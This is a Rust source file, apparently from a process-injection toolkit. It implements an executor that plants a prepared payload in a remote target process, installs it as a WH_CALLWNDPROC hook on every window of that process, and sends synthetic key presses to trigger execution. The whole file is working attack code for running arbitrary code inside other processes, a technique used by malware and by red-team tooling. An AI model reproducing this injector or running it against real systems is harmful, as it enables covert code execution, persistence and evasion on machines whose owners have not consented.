use std::thread::sleep;

use windows::Win32::Foundation::WPARAM;
use windows::Win32::UI::Input::KeyboardAndMouse::VK_SPACE;
use windows::Win32::UI::WindowsAndMessaging::{
    WH_CALLWNDPROC, WM_KEYDOWN, WM_KEYUP,
};

use super::Executor;
use crate::payload::Payload;
use crate::wrappers::{HandleWrapper as _, Hook, LocalModule, RemoteProcess};

pub(super) struct SetWindowsHookExExecutor;

impl Executor for SetWindowsHookExExecutor {
    fn execute(
        remote_process: &mut RemoteProcess,
        payload: Box<dyn Payload>,
    ) -> Result<(), Box<dyn std::error::Error>> {
        let windows = remote_process.get_windows()?;
        println!("Found {} windows in target process", windows.len());

        let prepared_payload = payload.prepare(remote_process)?;
        let remote_hook: Hook =
            unsafe { std::mem::transmute(prepared_payload.consume()) };
        let module = LocalModule::from_name("user32.dll")?;

        for window in &windows {
            let hook = window.set_windows_hook_ex(
                WH_CALLWNDPROC,
                Some(remote_hook),
                Some(&module),
            );
            if hook.is_err() {
                println!(
                    "Failed to install hook on window {:?} (thread id: {}): {:?}",
                    window.handle(),
                    window.tid(),
                    hook.err()
                );
                continue;
            }

            println!(
                "Installed hook on window {:?} (thread id: {})",
                window.handle(),
                window.tid()
            );
            let space_key = WPARAM(VK_SPACE.0 as usize);
            window.set_foreground()?;
            window.send_msg(WM_KEYDOWN, Some(space_key), None);
            sleep(std::time::Duration::from_millis(10));
            window.send_msg(WM_KEYUP, Some(space_key), None);
        }

        Ok(())
    }
}
